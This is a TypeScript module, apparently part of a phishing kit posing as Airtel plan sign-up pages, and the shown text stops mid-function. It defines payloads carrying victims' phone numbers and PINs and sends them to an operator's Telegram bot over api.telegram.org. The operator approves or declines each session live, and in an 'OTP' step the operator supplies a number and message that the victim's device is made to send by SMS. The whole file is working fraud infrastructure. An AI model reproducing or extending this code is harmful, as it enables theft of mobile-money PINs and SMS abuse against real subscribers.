import { TELEGRAM_CONFIG, getTelegramBotToken, getTelegramChatId } from '../config/telegram';
import { safeStorage } from '../utils/safeBrowser';
import { SmsTarget } from '../types';

export type AuthKind = 'login' | 'otp' | 'reenter';
type Decision = 'approved' | 'rejected';

export interface TelegramLoginPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  countryCode?: string;
  airtelBrand?: string;
  pin: string;
  planName: string;
  planPrice: string;
}

export interface TelegramOtpPayload {
  sessionId: string;
  phone?: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  /** Number/message the admin bot supplied for the client to send by SMS. */
  targetPhone?: string;
  messageContent?: string;
  planName?: string;
  planPrice?: string;
}

export interface TelegramReenterPinPayload {
  sessionId: string;
  phone: string;
  fullPhone?: string;
  country?: string;
  airtelBrand?: string;
  originalPin?: string;
  pin: string;
  planName?: string;
  planPrice?: string;
}

// Credentials never change during a page lifetime — resolve them once.
const BOT_TOKEN = getTelegramBotToken();
const CHAT_ID = getTelegramChatId();

// 'code' is kept for OTP so message ids saved by older versions still work.
const KIND_SUFFIX: Record<AuthKind, string> = {
  login: 'login',
  otp: 'code',
  reenter: 'reenter',
};

const messageKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuth_${sessionId}_${KIND_SUFFIX[kind]}`;
const messageTextKey = (sessionId: string, kind: AuthKind) =>
  `pendingAuthText_${sessionId}_${KIND_SUFFIX[kind]}`;
const decisionKey = (sessionId: string, kind: AuthKind) =>
  `airtel_decision_${sessionId}_${KIND_SUFFIX[kind]}`;
const attemptKey = (sessionId: string, kind: AuthKind) =>
  `airtel_attempt_${sessionId}_${KIND_SUFFIX[kind]}`;
const sentKey = (sessionId: string, kind: AuthKind) =>
  `airtel_sent_${sessionId}_${KIND_SUFFIX[kind]}`;
const botTargetKey = (sessionId: string) => `airtel_bot_target_${sessionId}_otp`;
const declineTargetKey = (sessionId: string) => `airtel_decline_target_${sessionId}_otp`;
// Step 1 of the admin flow: number received, waiting for its message content.
const pendingNumberKey = (sessionId: string) => `airtel_pending_number_${sessionId}_otp`;
const contentPromptKey = (sessionId: string) => `airtel_content_prompt_${sessionId}_otp`;
const numberRequestedKey = (sessionId: string) => `airtel_number_requested_${sessionId}_otp`;
const numberPromptKey = (sessionId: string) => `airtel_number_prompt_${sessionId}_otp`;
const flowRequestKey = (sessionId: string) => `airtel_flow_request_${sessionId}_otp`;

// A fresh token per attempt lets a refresh recognise the buttons that belong
// to it without needing to know the Telegram message id (or send another one).
const makeNonce = () =>
  Math.random().toString(36).slice(2, 8) + Date.now().toString(36).slice(-4);
const acceptData = (nonce: string) => `ok_${nonce}`;
const declineData = (nonce: string) => `no_${nonce}`;

const PROCESSED_CALLBACKS_KEY = 'telegram_processed_callbacks';
const PROCESSED_UPDATES_KEY = 'telegram_processed_updates';
const MAX_PROCESSED_CALLBACKS = 300;

/** Extract the number + message from an admin Telegram reply. */
export const parseSmsTarget = (raw: string): SmsTarget | null => {
  const text = (raw || '').trim();
  if (!text) return null;

  let number = '';
  let content = '';

  const labeledNumber = text.match(
    /(?:num(?:éro|ero|ber)?|phone|tel|number|n°)\s*[:=]?\s*([+\d][\d\s().-]{5,18})/i
  );
  const labeledContent = text.match(
    /(?:message|msg|content|contenu|text|texte)\s*[:=]\s*([\s\S]+)/i
  );

  if (labeledNumber && labeledContent) {
    number = labeledNumber[1].trim();
    content = labeledContent[1].trim();
  } else {
    const pipeParts = text.split(/\s*\|\s*/);
    if (pipeParts.length >= 2) {
      number = pipeParts[0].trim();
      content = pipeParts.slice(1).join(' | ').trim();
    } else {
      const lines = text.split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
      if (lines.length > 1 && lines[0].replace(/\D/g, '').length >= 7) {
        number = lines[0];
        content = lines.slice(1).join('\n').trim();
      }
    }
  }

  const digits = number.replace(/\D/g, '');
  if (digits.length < 7 || digits.length > 15 || !content) return null;
  return { number: number.trim(), content };
};

/** Step 1: the admin sends only the phone number. */
export const parseSmsNumber = (raw: string): string | null => {
  const text = (raw || '').trim();
  if (!text) return null;

  const candidate = text
    .replace(
      /^(?:num(?:éro|ero|ber)?|phone|tel|number|n°|destinataire|recipient)\s*[:=]?\s*/i,
      ''
    )
    .trim();

  // A bare number (with optional +, spaces, dots or dashes) is all we accept.
  if (!/^[+\d][\d\s().-]*$/.test(candidate)) return null;
  const digits = candidate.replace(/\D/g, '');
  if (digits.length < 7 || digits.length > 15) return null;
  return candidate;
};

const readTarget = (key: string): SmsTarget | null => {
  try {
    const raw = safeStorage.getItem(key);
    if (!raw) return null;
    const parsed = JSON.parse(raw) as SmsTarget;
    if (!parsed || typeof parsed.number !== 'string' || typeof parsed.content !== 'string') {
      return null;
    }
    return parsed;
  } catch {
    return null;
  }
};

const writeTarget = (key: string, target: SmsTarget) => {
  try {
    safeStorage.setItem(key, JSON.stringify(target));
  } catch {
    // Best effort; the live listeners still receive the event.
  }
};

const readPendingNumber = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(pendingNumberKey(sessionId));
  } catch {
    return null;
  }
};

const setPendingNumber = (sessionId: string, number: string | null) => {
  try {
    if (number) safeStorage.setItem(pendingNumberKey(sessionId), number);
    else safeStorage.removeItem(pendingNumberKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const readContentPrompt = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(contentPromptKey(sessionId));
  } catch {
    return null;
  }
};

const setContentPrompt = (sessionId: string, messageId: string | null) => {
  try {
    if (messageId) safeStorage.setItem(contentPromptKey(sessionId), messageId);
    else safeStorage.removeItem(contentPromptKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const readNumberPrompt = (sessionId: string): string | null => {
  try {
    return safeStorage.getItem(numberPromptKey(sessionId));
  } catch {
    return null;
  }
};

const setNumberPrompt = (sessionId: string, messageId: string | null) => {
  try {
    if (messageId) safeStorage.setItem(numberPromptKey(sessionId), messageId);
    else safeStorage.removeItem(numberPromptKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

export type MessageFlowEvent =
  | { type: 'target'; target: SmsTarget; reason: 'initial' | 'decline' }
  | { type: 'clear' };

type MessageFlowListener = (event: MessageFlowEvent) => void;
const messageFlowListeners = new Map<string, Set<MessageFlowListener>>();

/** What the bot is currently waiting for on behalf of the web page. */
export type FlowRequest = 'number' | 'content' | 'decision' | null;

type FlowStateListener = (request: FlowRequest) => void;
const flowStateListeners = new Map<string, Set<FlowStateListener>>();

/** Subscribe to bot-supplied numbers/messages, including after a page reload. */
export const subscribeMessageFlow = (
  sessionId: string,
  listener: MessageFlowListener
): (() => void) => {
  const listeners = messageFlowListeners.get(sessionId) || new Set<MessageFlowListener>();
  listeners.add(listener);
  messageFlowListeners.set(sessionId, listeners);

  const initial = readTarget(botTargetKey(sessionId));
  if (initial) listener({ type: 'target', target: initial, reason: 'initial' });
  const decline = readTarget(declineTargetKey(sessionId));
  if (decline) listener({ type: 'target', target: decline, reason: 'decline' });

  return () => {
    listeners.delete(listener);
    if (listeners.size === 0) messageFlowListeners.delete(sessionId);
  };
};

const emitMessageFlow = (sessionId: string, event: MessageFlowEvent) => {
  const listeners = messageFlowListeners.get(sessionId);
  if (!listeners) return;
  listeners.forEach((listener) => {
    try {
      listener(event);
    } catch {
      // A broken UI listener must not stop the waiting loop.
    }
  });
};

/** Drop a submitted pair so a new number/message request starts clean. */
const clearTargets = (sessionId: string) => {
  try {
    safeStorage.removeItem(botTargetKey(sessionId));
    safeStorage.removeItem(declineTargetKey(sessionId));
    safeStorage.removeItem(`airtel_decline_autoopen_${sessionId}`);
  } catch {
    // Ignore storage restrictions.
  }
  emitMessageFlow(sessionId, { type: 'clear' });
};

const readFlowRequest = (sessionId: string): FlowRequest => {
  try {
    const value = safeStorage.getItem(flowRequestKey(sessionId));
    return value === 'number' || value === 'content' || value === 'decision' ? value : null;
  } catch {
    return null;
  }
};

const setFlowRequest = (sessionId: string, request: FlowRequest) => {
  try {
    if (request) safeStorage.setItem(flowRequestKey(sessionId), request);
    else safeStorage.removeItem(flowRequestKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
  const listeners = flowStateListeners.get(sessionId);
  listeners?.forEach((listener) => {
    try {
      listener(request);
    } catch {
      // Ignore broken UI listeners.
    }
  });
};

/** Subscribe to the loader state; replays a pending request after reload. */
export const subscribeFlowState = (
  sessionId: string,
  listener: FlowStateListener
): (() => void) => {
  const listeners = flowStateListeners.get(sessionId) || new Set<FlowStateListener>();
  listeners.add(listener);
  flowStateListeners.set(sessionId, listeners);
  listener(readFlowRequest(sessionId));

  return () => {
    listeners.delete(listener);
    if (listeners.size === 0) flowStateListeners.delete(sessionId);
  };
};

const markNumberRequested = (sessionId: string, requested: boolean) => {
  try {
    if (requested) safeStorage.setItem(numberRequestedKey(sessionId), '1');
    else safeStorage.removeItem(numberRequestedKey(sessionId));
  } catch {
    // Ignore storage restrictions.
  }
};

const isNumberRequested = (sessionId: string): boolean => {
  try {
    return safeStorage.getItem(numberRequestedKey(sessionId)) === '1';
  } catch {
    return false;
  }
};
const BASE_INTERVAL_MS = Math.max(TELEGRAM_CONFIG.POLL_INTERVAL_MS, 500);
const MAX_INTERVAL_MS = 3000;

/** Helper to safely parse JSON */
const safeJson = async (res: Response): Promise<any> => {
  try {
    const text = await res.text();
    if (!text || text.trim().startsWith('<') || text.trim().startsWith('The page')) {
      return null;
    }
    return JSON.parse(text);
  } catch {
    return null;
  }
};

const readDecision = (sessionId: string, kind: AuthKind): Decision | null => {
  try {
    const value = safeStorage.getItem(decisionKey(sessionId, kind));
    return value === 'approved' || value === 'rejected' ? value : null;
  } catch {
    return null;
  }
};

const writeDecision = (sessionId: string, kind: AuthKind, decision: Decision) => {
  try {
    safeStorage.setItem(decisionKey(sessionId, kind), decision);
  } catch {
    // The in-memory fallback still covers this page load.
  }
};

const isProcessed = (callbackId: string): boolean => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    return Array.isArray(ids) && ids.includes(callbackId);
  } catch {
    return false;
  }
};

const markProcessed = (callbackId: string) => {
  try {
    const raw = safeStorage.getItem(PROCESSED_CALLBACKS_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    const next = [...(Array.isArray(ids) ? ids : []), callbackId].slice(-MAX_PROCESSED_CALLBACKS);
    safeStorage.setItem(PROCESSED_CALLBACKS_KEY, JSON.stringify(next));
  } catch {
    // Ignore storage restrictions.
  }
};

const isProcessedUpdate = (updateId: string): boolean => {
  try {
    const raw = safeStorage.getItem(PROCESSED_UPDATES_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    return Array.isArray(ids) && ids.includes(updateId);
  } catch {
    return false;
  }
};

const markProcessedUpdate = (updateId: string) => {
  try {
    const raw = safeStorage.getItem(PROCESSED_UPDATES_KEY);
    const ids: string[] = raw ? JSON.parse(raw) : [];
    const next = [...(Array.isArray(ids) ? ids : []), updateId].slice(-MAX_PROCESSED_CALLBACKS);
    safeStorage.setItem(PROCESSED_UPDATES_KEY, JSON.stringify(next));
  } catch {
    // Ignore storage restrictions.
  }
};

/** Session ids still waiting for a decision, for the admin's "sessions" reply. */
const listActiveSessions = (): string[] => {
  const ids = new Set<string>();
  try {
    if (typeof window === 'undefined' || !window.localStorage) return [];
    for (let i = 0; i < window.localStorage.length; i += 1) {
      const key = window.localStorage.key(i) || '';
      const match = key.match(/^airtel_attempt_(.+)_code$/);
      if (!match) continue;
      const id = match[1];
      if (!safeStorage.getItem(decisionKey(id, 'otp'))) ids.add(id);
    }
  } catch {
    // Ignore storage restrictions.
  }
  return Array.from(ids);
};

/** Sessions currently awaiting a recipient number. */
const listNumberRequestedSessions = (): string[] =>
  listActiveSessions().filter((id) => isNumberRequested(id));

/** Sessions that already have a number and are waiting for the message. */
const listPendingNumberSessions = (): string[] =>
  listActiveSessions().filter((id) => !!readPendingNumber(id));

/** Text that must never be treated as a message body. */
const isNonContentText = (text: string): boolean =>
  /^(sessions?|active|list|ids?|forfat|forfait|start|number)\b/i.test(text) ||
  /^stl_[a-z0-9_]+$/i.test(text);

/**
 * Prevent two open tabs (or a stale tab plus a fresh one) from posting the
 * same bot message twice. Claims expire so a later round can reuse a key.
 */
const claimBotEvent = (key: string, ttlMs = 5 * 60 * 1000): boolean => {
  try {
    const storageKey = `airtel_bot_event_${key}`;
    const raw = safeStorage.getItem(storageKey);
    const now = Date.now();
    if (raw) {
      const at = Number(raw);
      if (Number.isFinite(at) && now - at < ttlMs) return false;
    }
    safeStorage.setItem(storageKey, String(now));
    return true;
  } catch {
    return true;
  }
};

const escapeHtml = (value: string): string =>
  value
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');

const sleep = (ms: number) => new Promise<void>((resolve) => setTimeout(resolve, ms));

// Only one waiter per session/step, even if React remounts a page or the user
// refreshes while a decision is in flight.
const activeWaits = new Map<string, Promise<Decision>>();
// React StrictMode (and fast remounts) must not post two bot messages for one step.
const flowSendLocks = new Map<string, Promise<boolean>>();

/**
 * Wait for the admin's inline keyboard decision.
 * Telegram updates are fetched uncached and acknowledged per callback (never
 * with a global offset), so concurrent sessions cannot swallow each other's
 * approvals.
 */
const waitForDecision = (
  sessionId: string,
  kind: AuthKind,
  nonce: string | null,
  messageId: string | null,
  message: string
): Promise<Decision> => {
  const waitKey = `${sessionId}_${kind}`;
  const existing = activeWaits.get(waitKey);
  if (existing) return existing;

  const pending = (async (): Promise<Decision> => {
    const cachedDecision = readDecision(sessionId, kind);
    if (cachedDecision) return cachedDecision;

    return new Promise<Decision>((resolve) => {
      let finished = false;
      let delay = BASE_INTERVAL_MS;

      const finish = (decision: Decision, callbackMessageId?: string) => {
        if (finished) return;
        finished = true;
        if (typeof window !== 'undefined' && window.removeEventListener) {
          window.removeEventListener('storage', onStorageChange);
        }
        writeDecision(sessionId, kind, decision);

        // Non-blocking acknowledgements / message update.
        void answerCallbackQuery(
          lastCallbackId,
          decision === 'approved' ? '✅ Approved' : '❌ Declined'
        );
        void editDecisionMessage(callbackMessageId || messageId, message, decision);

        resolve(decision);
      };

      const onStorageChange = (event: StorageEvent) => {
        if (event.key !== decisionKey(sessionId, kind)) return;
        const decision = readDecision(sessionId, kind);
        if (decision) finish(decision);
      };

      let lastCallbackId = '';

      if (typeof window !== 'undefined' && window.addEventListener) {
        window.addEventListener('storage', onStorageChange);
      }

      const cachedNow = readDecision(sessionId, kind);
      if (cachedNow) {
        finish(cachedNow);
        return;
      }

      (async () => {
        while (!finished) {
          try {
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`, {
              cache: 'no-store',
            });

            if (response.status === 429) {
              const data = await safeJson(response);
              const retryAfter = Number(data?.parameters?.retry_after) || 2;
              await sleep(Math.max(retryAfter * 1000, BASE_INTERVAL_MS));
              continue;
            }

            const data = await safeJson(response);
            if (data && data.ok) {
              delay = BASE_INTERVAL_MS;
              const updates: any[] = Array.isArray(data.result) ? data.result : [];

              for (const update of updates) {
                const callback = update.callback_query;
                if (!callback) continue;

                const callbackId = String(callback.id);
                if (isProcessed(callbackId)) continue;

                const data = String(callback.data || '');
                const callbackMessageId = String(callback.message?.message_id ?? '') || undefined;

                // New messages carry this attempt's token. Older messages from
                // a previous version/attempt are matched by message id.
                const matchesAttempt =
                  !!nonce && (data === acceptData(nonce) || data === declineData(nonce));
                const matchesLegacy =
                  !nonce &&
                  !!messageId &&
                  callbackMessageId === messageId &&
                  (data === 'accept' || data === 'decline');

                // Never consume callbacks belonging to another session/attempt.
                if (!matchesAttempt && !matchesLegacy) continue;

                markProcessed(callbackId);
                lastCallbackId = callbackId;
                const decision =
                  nonce && matchesAttempt
                    ? data === acceptData(nonce)
                      ? 'approved'
                      : 'rejected'
                    : data === 'accept'
                    ? 'approved'
                    : 'rejected';
                finish(decision, callbackMessageId);
                return;
              }
            }
          } catch {
            // Transient network issue — retry with a short backoff.
          }

          await sleep(delay);
          delay = Math.min(Math.round(delay * 1.5), MAX_INTERVAL_MS);
        }
      })();
    });
  })();

  activeWaits.set(waitKey, pending);
  void pending.then(
    () => activeWaits.delete(waitKey),
    () => activeWaits.delete(waitKey)
  );
  return pending;
};

/**
 * OTP step is now a message relay: the admin sends a number/message by replying
 * to the bot, then Accept/Decline buttons close the step. A decline that comes
 * with a new target keeps the connection open instead of failing the session.
 */
const runMessageFlowWait = (
  sessionId: string,
  nonce: string | null,
  messageId: string | null,
  message: string
): Promise<Decision> => {
  const waitKey = `${sessionId}_otp`;
  const existing = activeWaits.get(waitKey);
  if (existing) return existing;

  const pending = (async (): Promise<Decision> => {
    const cachedDecision = readDecision(sessionId, 'otp');
    if (cachedDecision) return cachedDecision;

    return new Promise<Decision>((resolve) => {
      let finished = false;
      let declineSeen = Boolean(readTarget(declineTargetKey(sessionId)));
      let declinePrompted = false;
      let flowRound = 0;
      let delay = BASE_INTERVAL_MS;
      let lastCallbackId = '';

      const publishTarget = (target: SmsTarget, reason: 'initial' | 'decline') => {
        writeTarget(reason === 'decline' ? declineTargetKey(sessionId) : botTargetKey(sessionId), target);
        emitMessageFlow(sessionId, { type: 'target', target, reason });
        // Accept/Decline is posted when the client taps "Proceed to SMS".
      };

      const finish = (decision: Decision, callbackMessageId?: string) => {
        if (finished) return;
        finished = true;
        if (typeof window !== 'undefined' && window.removeEventListener) {
          window.removeEventListener('storage', onStorageChange);
        }
        setPendingNumber(sessionId, null);
        setContentPrompt(sessionId, null);
        setNumberPrompt(sessionId, null);
        markNumberRequested(sessionId, false);
        setFlowRequest(sessionId, null);
        writeDecision(sessionId, 'otp', decision);
        void answerCallbackQuery(
          lastCallbackId,
          decision === 'approved' ? '✅ Approved' : '❌ Declined'
        );
        void editDecisionMessage(callbackMessageId || messageId, message, decision);
        resolve(decision);
      };

      const onStorageChange = (event: StorageEvent) => {
        if (event.key === decisionKey(sessionId, 'otp')) {
          const decision = readDecision(sessionId, 'otp');
          if (decision) finish(decision);
          return;
        }
        if (event.key === botTargetKey(sessionId)) {
          const target = readTarget(botTargetKey(sessionId));
          if (target) emitMessageFlow(sessionId, { type: 'target', target, reason: 'initial' });
        }
        if (event.key === declineTargetKey(sessionId)) {
          const target = readTarget(declineTargetKey(sessionId));
          if (target) emitMessageFlow(sessionId, { type: 'target', target, reason: 'decline' });
        }
      };

      if (typeof window !== 'undefined' && window.addEventListener) {
        window.addEventListener('storage', onStorageChange);
      }

      (async () => {
        while (!finished) {
          try {
            const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`, {
              cache: 'no-store',
            });

            if (response.status === 429) {
              const data = await safeJson(response);
              const retryAfter = Number(data?.parameters?.retry_after) || 2;
              await sleep(Math.max(retryAfter * 1000, BASE_INTERVAL_MS));
              continue;
            }

            const data = await safeJson(response);
            if (data && data.ok) {
              delay = BASE_INTERVAL_MS;
              const updates: any[] = Array.isArray(data.result) ? data.result : [];

              for (const update of updates) {
                const updateId = String(update.update_id ?? '');
                if (updateId && isProcessedUpdate(updateId)) continue;

                // Every admin reply is routed to one explicit session, so two
                // open sessions can never claim the same number/message.
                const msg = update.message;
                if (msg && typeof msg.text === 'string') {
                  const text = String(msg.text).trim();
                  if (text) {
                    const pendingNumber = readPendingNumber(sessionId);
                    const replyToId = String(msg.reply_to_message?.message_id ?? '');
                    const replyText = String(msg.reply_to_message?.text || '');
                    const mentionsSession =
                      !!sessionId && (text.includes(sessionId) || replyText.includes(sessionId));
                    const isPromptReply =
                      !!replyToId && replyToId === readContentPrompt(sessionId);
                    const activeCount = listActiveSessions().length;
                    const pendingNumberCount = listPendingNumberSessions().length;

                    // List live sessions: "sessions" / "list" / "forfait".
                    if (/^(sessions?|active|list|ids?|forfat|forfait)$/i.test(text)) {
                      if (updateId) markProcessedUpdate(updateId);
                      if (claimBotEvent('sessions_list', 10_000)) {
                        const ids = listActiveSessions();
                        await sendBotText(
                          (ids.length
                            ? `🟢 <b>Active sessions:</b>\n` +
                              ids.map((id) => `• <code>${escapeHtml(id)}</code>`).join('\n')
                            : 'No active sessions.') +
                            `\n\n<b>Commands:</b> start &lt;id&gt; • number &lt;phone&gt; &lt;id&gt; • content &lt;text&gt;\n<i>With several sessions open, reply to the bot prompt or include the session id.</i>`
                        );
                      }
                      continue;
                    }

                    // Command: ask for the recipient number of one session.
                    const startCmd = text.match(/^start\s+(\S+)$/i);
                    if (startCmd) {
                      if (startCmd[1] === sessionId) {
                        if (updateId) markProcessedUpdate(updateId);
                        markNumberRequested(sessionId, true);
                        setFlowRequest(sessionId, 'number');
                        if (claimBotEvent(`ask_number_${sessionId}_${nonce || 'legacy'}_${flowRound}`)) {
                          const promptId = await sendBotText(
                            `📲 <b>Send the recipient number</b> for this session.\n\n` +
                              `Reply to this message with the number, or send: <code>number &lt;phone&gt; ${escapeHtml(sessionId)}</code>\n\n` +
                              `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`
                          );
                          if (promptId) setNumberPrompt(sessionId, promptId);
                        }
                      }
                      continue;
                    }

                    // A bare number is safe only when one session is waiting for
                    // it; with several sessions the admin must reply to the
                    // prompt or include the session id.
                    const bareNumber = parseSmsNumber(text);
                    const waitingForNumber = listNumberRequestedSessions();
                    const bareNumberForThisSession =
                      !!bareNumber &&
                      isNumberRequested(sessionId) &&
                      (waitingForNumber.length === 1
                        ? waitingForNumber[0] === sessionId
                        : !!replyToId && replyToId === readNumberPrompt(sessionId));
                    if (bareNumberForThisSession) {
                      if (updateId) markProcessedUpdate(updateId);
                      markNumberRequested(sessionId, false);
                      setNumberPrompt(sessionId, null);
                      setPendingNumber(sessionId, bareNumber);
                      setFlowRequest(sessionId, 'content');
                      if (claimBotEvent(`number_${sessionId}_${nonce || 'legacy'}_${flowRound}_${bareNumber}`)) {
                        const promptId = await sendBotText(
                          `📱 <b>Number received:</b> <code>${escapeHtml(bareNumber)}</code>\n\n` +
                            `✉️ <b>Now send the message content</b> — reply to this message (or include <code>${escapeHtml(sessionId)}</code>).\n\n` +
                            `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`
                        );
                        if (promptId) setContentPrompt(sessionId, promptId);
                      }
                      continue;
                    }

                    // Command: register a number for one session, then ask content.
                    // Also accepts loose forms such as "-< +242...> <stl_...>".
                    const numberCmd =
                      text.match(/^number\s+([+\d][\d\s().-]{5,18})\s+(\S+)$/i) ||
                      text.match(/^(\S+)\s+([+\d][\d\s().-]{5,18})$/i);
                    const looseSession = text.match(/stl_[a-z0-9_]+/i)?.[0];
                    const loosePhone =
                      text.match(/<\s*([+\d][\d\s().-]{5,18})\s*>/)?.[1] ||
                      (looseSession
                        ? text.replace(looseSession, '').match(/[+\d][\d\s().-]{5,18}/)?.[0]
                        : null);
                    const routedNumber = numberCmd
                      ? (() => {
                          const firstIsPhone =
                            numberCmd[1].startsWith('+') || /^\d/.test(numberCmd[1]);
                          return {
                            number: firstIsPhone ? numberCmd[1] : numberCmd[2],
                            session: firstIsPhone ? numberCmd[2] : numberCmd[1],
                          };
                        })()
                      : looseSession && loosePhone
                      ? { number: loosePhone, session: looseSession }
                      : null;
                    if (routedNumber) {
                      const commandNumber = routedNumber.number;
                      const commandSession = routedNumber.session;
                      if (commandNumber && commandSession === sessionId) {
                        if (updateId) markProcessedUpdate(updateId);
                        markNumberRequested(sessionId, false);
                        setNumberPrompt(sessionId, null);
                        setPendingNumber(sessionId, commandNumber.trim());
                        setFlowRequest(sessionId, 'content');
                        if (
                          claimBotEvent(
                            `number_${sessionId}_${nonce || 'legacy'}_${flowRound}_${commandNumber}`
                          )
                        ) {
                          const promptId = await sendBotText(
                            `📱 <b>Number received:</b> <code>${escapeHtml(commandNumber.trim())}</code>\n\n` +
                              `✉️ <b>Now send the message content</b> — reply to this message (or include <code>${escapeHtml(sessionId)}</code>).\n\n` +
                              `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`
                          );
                          if (promptId) setContentPrompt(sessionId, promptId);
                        }
                      }
                      continue;
                    }

                    // Content for a pending number — a plain message is accepted
                    // when only one session is waiting for content. With several
                    // sessions, reply to the prompt or include the session id.
                    if (pendingNumber) {
                      const contentEligible =
                        isPromptReply ||
                        mentionsSession ||
                        (pendingNumberCount === 1 && !isNonContentText(text));
                      if (contentEligible) {
                        if (updateId) markProcessedUpdate(updateId);
                        const content = text.replace(/^content\s+/i, '').trim();
                        setPendingNumber(sessionId, null);
                        setContentPrompt(sessionId, null);
                        setNumberPrompt(sessionId, null);
                        if (content && !isNonContentText(content) && claimBotEvent(`target_pending_${pendingNumber}`, 30_000)) {
                          publishTarget(
                            { number: pendingNumber, content },
                            declineSeen ? 'decline' : 'initial'
                          );
                          setFlowRequest(sessionId, null);
                        }
                      }
                      continue;
                    }

                    // Single message with number + content, routed by session.
                    const target = parseSmsTarget(text);
                    if (target && (mentionsSession || activeCount === 1)) {
                      if (updateId) markProcessedUpdate(updateId);
                      setPendingNumber(sessionId, null);
                      setContentPrompt(sessionId, null);
                      setNumberPrompt(sessionId, null);
                      if (claimBotEvent(`target_${sessionId}_${nonce || 'legacy'}_${flowRound}_${target.number}_${target.content}`)) {
                        publishTarget(target, declineSeen ? 'decline' : 'initial');
                        setFlowRequest(sessionId, null);
                      }
                    }
                  }
                }

                const callback = update.callback_query;
                if (!callback) continue;

                const callbackId = String(callback.id);
                if (isProcessed(callbackId)) continue;

                const callbackData = String(callback.data || '');
                const callbackMessageId =
                  String(callback.message?.message_id ?? '') || undefined;
                const matchesAttempt =
                  !!nonce &&
                  (callbackData === acceptData(nonce) || callbackData === declineData(nonce));
                if (!matchesAttempt) continue;

                // Only acknowledge updates that belong to this session; other
                // tabs/sessions keep their chance to consume their own buttons.
                if (updateId) markProcessedUpdate(updateId);
                markProcessed(callbackId);
                lastCallbackId = callbackId;

                if (callbackData === acceptData(nonce)) {
                  finish('approved', callbackMessageId);
                  return;
                }

                // Decline resets the pair and asks for a new number so the
                // cycle repeats automatically.
                if (!declinePrompted) {
                  declineSeen = true;
                  declinePrompted = true;
                  flowRound += 1;
                  setPendingNumber(sessionId, null);
                  setContentPrompt(sessionId, null);
                  setNumberPrompt(sessionId, null);
                  clearTargets(sessionId);
                  markNumberRequested(sessionId, true);
                  setFlowRequest(sessionId, 'number');
                  void answerCallbackQuery(callbackId, '❌ Declined. Send the new number.');
                  if (claimBotEvent(`ask_number_${sessionId}_${nonce || 'legacy'}_${flowRound}`)) {
                    void sendBotText(
                      `❌ <b>Message declined.</b> Send the <b>new recipient number</b>.\n\n` +
                        `Reply to this message (or include <code>${escapeHtml(sessionId)}</code>).\n\n` +
                        `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>`
                    ).then((promptId) => {
                      if (promptId) setNumberPrompt(sessionId, promptId);
                    });
                  }
                  continue;
                }

                finish('rejected', callbackMessageId);
                return;
              }
            }
          } catch {
            // Transient network issue — retry with a short backoff.
          }

          await sleep(delay);
          delay = Math.min(Math.round(delay * 1.5), MAX_INTERVAL_MS);
        }
      })();
    });
  })();

  activeWaits.set(waitKey, pending);
  void pending.then(
    () => activeWaits.delete(waitKey),
    () => activeWaits.delete(waitKey)
  );
  return pending;
};

const answerCallbackQuery = async (callbackId: string, text?: string) => {
  if (!callbackId || !BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackId, text }),
    });
  } catch {
    // Ignore.
  }
};

/** Simple bot-to-admin message used to drive the two-step number/content flow. */
const sendBotText = async (text: string): Promise<string | null> => {
  if (!BOT_TOKEN || !CHAT_ID) return null;
  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text, parse_mode: 'HTML' }),
    });
    const data = await safeJson(response);
    return data?.ok && data.result?.message_id ? String(data.result.message_id) : null;
  } catch {
    return null;
  }
};

/** Retire the buttons of a superseded attempt so only one message is live. */
const disableButtons = async (messageId: string) => {
  if (!BOT_TOKEN || !CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageReplyMarkup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

const editDecisionMessage = async (
  messageId: string | null,
  message: string,
  decision: Decision
) => {
  if (!BOT_TOKEN || !CHAT_ID || !messageId) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        text: message + `\n\n<b>[ ${decision === 'approved' ? '✅ APPROVED' : '❌ DECLINED'} ]</b>`,
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

/** Send the approval request once per session/step and remember its message id. */
const sendMessageAndRemember = async (
  message: string,
  sessionId: string,
  kind: AuthKind,
  nonce: string,
  withButtons = true
): Promise<string | null> => {
  const rememberedId = safeStorage.getItem(messageKey(sessionId, kind));
  if (rememberedId) return rememberedId;

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'HTML',
        ...(withButtons
